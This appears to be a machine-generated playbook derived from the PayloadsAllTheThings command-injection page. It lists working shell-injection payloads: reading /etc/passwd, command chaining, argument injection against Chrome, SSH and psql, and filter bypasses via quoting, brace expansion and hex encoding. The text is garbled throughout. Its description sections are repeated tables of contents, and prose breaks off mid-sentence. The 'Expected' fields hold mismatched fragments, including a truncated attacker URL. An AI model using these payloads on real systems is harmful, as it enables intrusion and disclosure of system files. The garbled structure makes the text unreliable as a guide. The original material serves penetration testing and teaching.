# Command Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-34E82B56C526A3D1`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Command Injection/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Command%20Injection/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology Basic Commands Chaining Commands Argument Injection Inside A Command Filter Bypasses Bypass Without Space Bypass With A Line Return Bypass With Backslash Newline Bypass With Tilde Expansion Bypass With Brace Expansion Bypass Characters Filter Bypass Characters Filter Via Hex Encoding Bypass With Single Quote Bypass With Double Quote Bypass With Backticks Bypass With Backslash And Slash Bypass With $@ Bypass With $() Bypass With Variable Expansion Bypass With Wildcards Bypass With Random Case Data Exfiltration Time Based Data Exfiltration Dns Based Data Exfiltration Polyglot Command Injection Tricks Backgrounding Long Running Commands Remove Arguments After The Injection Labs Challenge References

## Concept

Tools Methodology Basic Commands Chaining Commands Argument Injection Inside A Command Filter Bypasses Bypass Without Space Bypass With A Line Return Bypass With Backslash Newline Bypass With Tilde Expansion Bypass With Brace Expansion Bypass Characters Filter Bypass Characters Filter Via Hex Encoding Bypass With Single Quote Bypass With Double Quote Bypass With Backticks Bypass With Backslash And Slash Bypass With $@ Bypass With $() Bypass With Variable Expansion Bypass With Wildcards Bypass With Random Case Data Exfiltration Time Based Data Exfiltration Dns Based Data Exfiltration Polyglot Command Injection Tricks Backgrounding Long Running Commands Remove Arguments After The Injection Labs Challenge References

## Objective

Reproduce the documented solution for Command Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Methodology
- Basic Commands
- Chaining Commands
- Argument Injection

## Tools

burpsuite, curl, wget, strings, file

## Phases

### analysis: Methodology

Command injection, also known as shell injection, is a type of attack in which the attacker can execute arbitrary commands on the host operating system via a vulnerable application. This vulnerability can exist when an application passes unsafe user-supplied data (forms, cookies, HTTP headers, etc.) to a system shell. In this context, the system shell is a command-line interface that processes commands to be executed, typically on a Unix or Linux system. The danger of command injection is that i

**Expected:** revealing sensitive information.

### analysis: Basic Commands

Execute the command and voila :p

```bash
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
...
```

### analysis: Chaining Commands

In many command-line interfaces, especially Unix-like systems, there are several characters that can be used to chain or manipulate commands. ; (Semicolon): Allows you to execute multiple commands sequentially. && (AND): Execute the second command only if the first command succeeds (returns a zero exit status). (OR): Execute the second command only if the first command fails (returns a non-zero exit status). & (Background): Execute the command in the background, allowing the user to continue usi

```bash
command1; command2   # Execute command1 and then command2
command1 && command2 # Execute command2 only if command1 succeeds
command1 || command2 # Execute command2 only if command1 fails
command1 & command2  # Execute command1 in the background
command1 | command2  # Pipe the output of command1 into command2
```

**Expected:** returns a zero exit status).

**Fallback:** if the first command fails (returns a non-zero exit status).

### exploitation: Argument Injection

Gain a command execution when you can only append arguments to an existing command. Use this website Argument Injection Vectors - Sonar to find the argument to inject to gain command execution. Chrome chrome '--gpu-launcher="id>/tmp/foo"' SSH ssh '-oProxyCommand="touch /tmp/foo"' foo@foo psql psql -o'|id>/tmp/foo' Argument injection can be abused using the worstfit technique. In the following example, the payload ＂ --use-askpass=calc ＂ is using fullwidth double quotes (U+FF02) instead of the reg

```php
$url = "https://example.tld/" . $_GET['path'] . ".txt";
system("wget.exe -q " . escapeshellarg($url));
```

**Expected:** output Write to file instead of stdout curl http://[ATTACKER.

### exploitation: Bypass With A Line Return

Commands can also be run in sequence with newlines

```bash
original_cmd_by_server
ls
```

### exploitation: Bypass With Tilde Expansion

Perform the documented Bypass With Tilde Expansion step.

```bash
echo ~+
echo ~-
```

### exploitation: Bypass With Brace Expansion

Perform the documented Bypass With Brace Expansion step.

**Expected:** {,ip,a}
{,ifconfig}
{,ifconfig,eth0}
{l,-lh}s
{,echo,#test}
{,$"whoami",}
{,/?s?/?i?/c?t,/e??/p??s??,}

### exploitation: Bypass Characters Filter

Commands execution without backslash and slash - linux bash

**Expected:** swissky@crashlab:~$ echo ${HOME:0:1}
/

swissky@crashlab:~$ cat ${HOME:0:1}etc${HOME:0:1}passwd
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ echo . | tr '!-0' '"-1'
/

swissky@crashlab:~$ tr '!-0' '"-1' <<< .
/

swissky@crashlab:~$ cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
root:x:0:0:root:/root:/bin/bash

### exploitation: Bypass Characters Filter Via Hex Encoding

Perform the documented Bypass Characters Filter Via Hex Encoding step.

**Expected:** swissky@crashlab:~$ echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"
/etc/passwd

swissky@crashlab:~$ cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat $abc
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ `echo $'cat\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'`
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ xxd -r -p <<< 2f6574632f706173737764
/etc/passwd

swissky@crashlab:~$ cat `xxd -r -p <<< 2f6574632f706173737764`
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ xxd -r -ps <(echo 2f6574632f706173737764)
/etc/passwd

swissky@crashlab:~$ cat `xxd -r -ps <(echo 2f6574632f706173737764)`
root:x:0:0:root:/root:/bin/bash

### exploitation: Bypass With Single Quote

Perform the documented Bypass With Single Quote step.

```bash
w'h'o'am'i
wh''oami
'w'hoami
```

### exploitation: Bypass With Double Quote

Perform the documented Bypass With Double Quote step.

```bash
w"h"o"am"i
wh""oami
"wh"oami
```

### exploitation: Bypass With Backticks

Perform the documented Bypass With Backticks step.

```bash
wh``oami
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Command Injection/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Command%20Injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
